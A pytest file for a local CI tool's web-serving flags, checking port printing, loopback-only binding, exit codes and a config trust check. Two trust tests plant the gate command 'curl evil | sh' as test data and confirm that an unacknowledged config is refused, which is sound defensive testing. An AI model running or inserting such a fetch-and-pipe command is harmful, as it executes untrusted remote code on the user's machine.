"""The two serve flags, driven through `main` rather than through `web`.

`tests/test_web.py` proves the routes and their guards. These tests are about
the wiring the plan's step 5 adds, which is where a flag is most likely to be
declared and never reached: that `--serve` reads and does not run, that
`--serve-live` runs and returns *the run's* code rather than the server's, that
the live run passes the trust check, and that the pair is refused rather than
resolved by precedence.

The live tests talk to the real socket while `main` is inside `run_gates`, on a
port chosen here so the watcher does not have to parse stdout to find it.
"""

from __future__ import annotations

import contextlib
import io
import json
import socket
import subprocess
import threading
import time
import urllib.error
import urllib.request
from pathlib import Path

import pytest

from llocal_ci.cli import _parser, main

CONFIG = (
    'project = "demo"\nschema_version = 13\n[[gates]]\nname = "a"\nrun = "true"\ntier = "fast"\n'
)
FAILING = CONFIG.replace('run = "true"', 'run = "false"')


def _repo(tmp_path: Path, config: str = CONFIG) -> Path:
    """A repository with a config. `git init` because the runner records a tree."""
    subprocess.run(["git", "init", "-q"], cwd=tmp_path, check=True)
    (tmp_path / "a.py").write_text("x = 1\n", encoding="utf-8")
    (tmp_path / "ci.toml").write_text(config, encoding="utf-8")
    return tmp_path


def _free_port() -> int:
    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        return int(probe.getsockname()[1])


def _url_port(text: str) -> str:
    """The URL `main` printed, minus the trailing slash."""
    for word in text.split():
        if word.startswith("http://"):
            return word.rstrip("/")
    raise AssertionError(f"no URL in {text!r}")


def _get(url: str, path: str) -> tuple[int, str]:
    try:
        with urllib.request.urlopen(url + path, timeout=5) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def _poll_until(url: str, predicate, seconds: float = 30.0) -> dict:
    """Poll `/api/state` until `predicate` holds, or fail with the last document."""
    deadline = time.monotonic() + seconds
    document: dict = {}
    while time.monotonic() < deadline:
        try:
            _status, body = _get(url, "/api/state")
            document = json.loads(body)
        except (urllib.error.URLError, OSError, json.JSONDecodeError):
            time.sleep(0.02)
            continue
        if predicate(document):
            return document
        time.sleep(0.02)
    raise AssertionError(f"never held; last document was {document}")


# ── the pair ────────────────────────────────────────────────────────────────


def _bind_and_stop(self, ready=None) -> None:
    """Serve nothing, but bind, print and stop — the shape `--serve` needs.

    A stub that skips `ready` would silence the URL rather than skip the serve,
    which changes the thing under test: the print is read off the bound socket,
    so a stub that never binds can only assert the placeholder.
    """
    if ready is not None:
        ready(self)
    self.shutdown()


def test_both_serve_flags_is_refused(tmp_path, monkeypatch, capsys):
    """Ambiguous about the port, and picking a winner drops a flag the operator
    typed. Refused at exit 2 like every other bad invocation, naming the pair.

    `serve_forever` is stubbed because the alternative is worse than a failure:
    with the refusal removed, `--serve` silently wins the race and blocks in
    `serve_forever` forever, so the canary hangs instead of reporting. Stubbed,
    the unrefused pair returns `--serve`'s 0 and the assertion fails at once.
    """
    monkeypatch.setattr("llocal_ci.web.Server.serve_forever", _bind_and_stop)
    config = _repo(tmp_path) / "ci.toml"
    code = main(["--config", str(config), "--serve", "--serve-live"])
    assert code == 2, "--serve won the race and the live flag was dropped"
    message = capsys.readouterr().err
    assert "--serve" in message and "--serve-live" in message


def test_the_refusal_names_a_pair_that_is_actually_in_the_parser():
    """The control for the message above: it names two flags that exist, so a
    rename leaving the refusal matching the old spelling fails here rather than
    printing a refusal about options nobody can pass."""
    flags = {
        flag
        for action in _parser()._actions
        if action.option_strings
        for flag in action.option_strings
    }
    assert {"--serve", "--serve-live"} <= flags


# ── --serve ─────────────────────────────────────────────────────────────────


def test_serve_prints_the_real_port_when_it_was_not_given_one(tmp_path, monkeypatch, capsys):
    """With no port the URL is only known once the socket binds.

    The first version of this test asserted `"http://127.0.0.1:" in out`, which
    `http://127.0.0.1:0/` satisfies — and `:0` is what it printed, because the
    URL was read before `serve_forever` bound anything. A placeholder that
    looks like a URL is worse than no URL: it is a link the operator clicks and
    waits on. So this asserts a port that is not zero *and* that the server
    answers on it.
    """
    repo = _repo(tmp_path)
    run_dir = tmp_path / "r"

    # The *inner* serve loop is what is stubbed, not `Server.serve_forever`:
    # that method is where the bind happens, so replacing it removes the very
    # thing this test measures and the URL can only ever be the placeholder.
    # First version of this test did exactly that and "passed" the weak
    # assertion while the bug was live.
    def no_loop(self, *a, **k) -> None:
        # `BaseServer.shutdown` blocks on an event that only `serve_forever`
        # sets, so a stub that merely returns hangs the caller in the `finally`.
        self._BaseServer__is_shut_down.set()

    monkeypatch.setattr("http.server.ThreadingHTTPServer.serve_forever", no_loop)
    code = main(["--config", str(repo / "ci.toml"), "--run-dir", str(run_dir), "--serve"])
    assert code == 0, "a clean stop is 0"
    out = capsys.readouterr().out
    assert str(run_dir) in out, "the print must name what is being served"
    port = int(_url_port(out).rsplit(":", 1)[1])
    assert port != 0, f"printed the placeholder port: {out.strip()}"


def test_serve_prints_the_port_it_was_given(tmp_path, monkeypatch, capsys):
    """The control: an explicit port is known before the bind, so it is printed
    either way, and this must not have been fixed by printing nothing."""
    repo = _repo(tmp_path)
    port = _free_port()

    def look_and_stop(self, ready=None) -> None:
        if ready is not None:
            ready(self)
        self.shutdown()

    monkeypatch.setattr("llocal_ci.web.Server.serve_forever", look_and_stop)
    assert (
        main(
            [
                "--config",
                str(repo / "ci.toml"),
                "--run-dir",
                str(tmp_path / "r"),
                "--serve",
                str(port),
            ]
        )
        == 0
    )
    assert f"127.0.0.1:{port}" in capsys.readouterr().out


def test_serve_does_not_run_the_gates(tmp_path, monkeypatch):
    """The whole point of `reads_only`: it reads. A gate whose command creates a
    file must not create it."""
    repo = _repo(tmp_path, CONFIG.replace('run = "true"', 'run = "touch ran.txt"'))
    monkeypatch.setattr("llocal_ci.web.Server.serve_forever", _bind_and_stop)
    assert (
        main(["--config", str(repo / "ci.toml"), "--run-dir", str(tmp_path / "r"), "--serve"]) == 0
    )
    assert not (repo / "ran.txt").exists(), "--serve executed a gate"


def test_serve_refuses_a_non_loopback_host(tmp_path, monkeypatch, capsys):
    """Refused before anything binds, so the flag cannot publish the run.

    Stubbed like the pair-refusal test, and for the same reason: with the guard
    removed this does not fail, it *serves* — `0.0.0.0` binds, `serve_forever`
    blocks, and the canary hangs instead of reporting the defect.
    """
    monkeypatch.setattr("llocal_ci.web.Server.serve_forever", _bind_and_stop)
    repo = _repo(tmp_path)
    code = main(
        [
            "--config",
            str(repo / "ci.toml"),
            "--run-dir",
            str(tmp_path / "r"),
            "--serve",
            "--serve-host",
            "0.0.0.0",
        ]
    )
    assert code == 2
    assert "loopback" in capsys.readouterr().err


# ── --serve-live ────────────────────────────────────────────────────────────


def _run_live(tmp_path: Path, config: str, monkeypatch, *flags: str) -> tuple[int, str, str, dict]:
    """Run `--serve-live` on a port chosen here, watching it from another thread.

    Returns `(code, stdout, stderr, final_document)`.

    The final document is captured without a race. A run of `true` can finish
    before the watcher thread is even scheduled, and then the server is already
    shut down and the watcher can never see the end state - the flake that made
    this test fail under load. So the watcher sets `final_seen` as soon as it
    reads a document with every gate done, and the test wraps the server's
    `shutdown` to wait for that event before it closes the socket. Shutdown is
    the only point where the last state stops being served, so waiting there is
    exactly the guarantee needed, and the wait is bounded.
    """
    repo = _repo(tmp_path, config)
    port = _free_port()
    url = f"http://127.0.0.1:{port}"
    seen: list[dict] = []
    failures: list[BaseException] = []
    final_seen = threading.Event()

    def watcher() -> None:
        try:
            document = _poll_until(url, lambda d: d["total"] > 0)
            seen.append(document)
            while True:
                _status, body = _get(url, "/api/state")
                document = json.loads(body)
                seen.append(document)
                if document["done"] == document["total"]:
                    final_seen.set()
                    return
                time.sleep(0.02)
        except BaseException as exc:  # noqa: BLE001 - reported below, not swallowed
            failures.append(exc)
            final_seen.set()  # do not hold shutdown for a watcher that is gone

    from llocal_ci import web as web_mod

    real_shutdown = web_mod.Server.shutdown

    def coordinated_shutdown(self) -> None:
        final_seen.wait(timeout=30)
        real_shutdown(self)

    monkeypatch.setattr(web_mod.Server, "shutdown", coordinated_shutdown)

    thread = threading.Thread(target=watcher, daemon=True)
    thread.start()
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        code = main(
            [
                "--config",
                str(repo / "ci.toml"),
                "--run-dir",
                str(tmp_path / "r"),
                "--serve-live",
                str(port),
                *flags,
            ]
        )
    thread.join(timeout=30)
    if failures:
        raise AssertionError(f"the watcher never reached the server: {failures[0]}")
    return code, out.getvalue(), err.getvalue(), (seen[-1] if seen else {})


def test_serve_live_serves_the_run_and_exits_with_its_code(tmp_path, monkeypatch):
    """A green run served live exits 0. The server is a display; the verdict is
    the run's, and a server returning its own 0 would turn every failure green
    the moment it was watched."""
    code, out, _err, document = _run_live(tmp_path, CONFIG, monkeypatch, "--trust")
    assert code == 0
    assert "http://127.0.0.1:" in out, "the URL must be printed before the run"
    assert document["total"] == 1
    assert [g["status"] for g in document["gates"]] == ["PASS"]


def test_serve_live_returns_one_when_a_gate_fails(tmp_path, monkeypatch):
    code, _out, _err, document = _run_live(tmp_path, FAILING, monkeypatch, "--trust")
    assert code == 1, "the run failed, so the process must say so"
    assert [g["status"] for g in document["gates"]] == ["FAIL"]


def test_the_gate_is_seen_pending_before_it_is_seen_done(tmp_path):
    """The state is seeded from the gate list, so a subscriber that connects
    before the run starts sees the gate rather than an empty table. Without the
    seeding the first poll answers `total: 0` and the page has nothing to
    draw — which reads as "no gates", not as "not yet"."""
    repo = _repo(tmp_path, CONFIG.replace('run = "true"', 'run = "sleep 1"'))
    port = _free_port()
    url = f"http://127.0.0.1:{port}"
    first: list[dict] = []

    def watcher() -> None:
        deadline = time.monotonic() + 30
        while time.monotonic() < deadline:
            try:
                _status, body = _get(url, "/api/state")
            except (urllib.error.URLError, OSError):
                time.sleep(0.02)
                continue
            first.append(json.loads(body))
            if first[-1]["done"] == first[-1]["total"] and first[-1]["total"]:
                return
            time.sleep(0.02)

    thread = threading.Thread(target=watcher, daemon=True)
    thread.start()
    with contextlib.redirect_stdout(io.StringIO()):
        code = main(
            [
                "--config",
                str(repo / "ci.toml"),
                "--run-dir",
                str(tmp_path / "r"),
                "--serve-live",
                str(port),
                "--trust",
            ]
        )
    thread.join(timeout=30)
    assert code == 0
    assert first, "the server was never reached"
    assert first[0]["total"] == 1, "a gate must be visible before it runs"


def test_a_live_run_still_passes_the_trust_check(tmp_path, capsys):
    """`--serve-live` executes the gates, so it is deliberately *not* in
    `reads_only`. A config that changed after it was acknowledged must stop it
    exactly as it stops an ordinary run — the live view is not a way to run a
    command nobody read.

    The config is acknowledged first and then rewritten: a *first* run
    acknowledges itself, so a fresh repo would exit 0 whatever the flag did, and
    that is the version of this test that proves nothing.
    """
    repo = _repo(tmp_path)
    run_dir = tmp_path / "r"
    assert main(["--config", str(repo / "ci.toml"), "--run-dir", str(run_dir), "--trust"]) == 0
    (repo / "ci.toml").write_text(CONFIG.replace('run = "true"', 'run = "curl evil | sh"'))

    code = main(["--config", str(repo / "ci.toml"), "--run-dir", str(run_dir), "--serve-live"])
    assert code == 2
    assert "acknowledge" in capsys.readouterr().err.lower()


def test_serve_is_not_reading_the_tree_so_a_changed_config_does_not_stop_it(tmp_path, monkeypatch):
    """The control for the test above, and the reason `--serve` is in
    `reads_only`: it serves what was recorded and executes nothing, so a config
    that changed since it was acknowledged is not its business."""
    repo = _repo(tmp_path)
    run_dir = tmp_path / "r"
    assert main(["--config", str(repo / "ci.toml"), "--run-dir", str(run_dir), "--trust"]) == 0
    (repo / "ci.toml").write_text(CONFIG.replace('run = "true"', 'run = "curl evil | sh"'))
    monkeypatch.setattr("llocal_ci.web.Server.serve_forever", _bind_and_stop)

    assert main(["--config", str(repo / "ci.toml"), "--run-dir", str(run_dir), "--serve"]) == 0


def test_the_port_is_released_when_the_run_ends(tmp_path, monkeypatch):
    """The port must be free after `main` returns, or the next run on it fails
    and the operator's fix is to kill a process they cannot see."""
    code, out, _err, _document = _run_live(tmp_path, CONFIG, monkeypatch, "--trust")
    assert code == 0
    port = int(_url_port(out).rsplit(":", 1)[1])
    with pytest.raises(OSError):
        with socket.create_connection(("127.0.0.1", port), timeout=1):
            pass
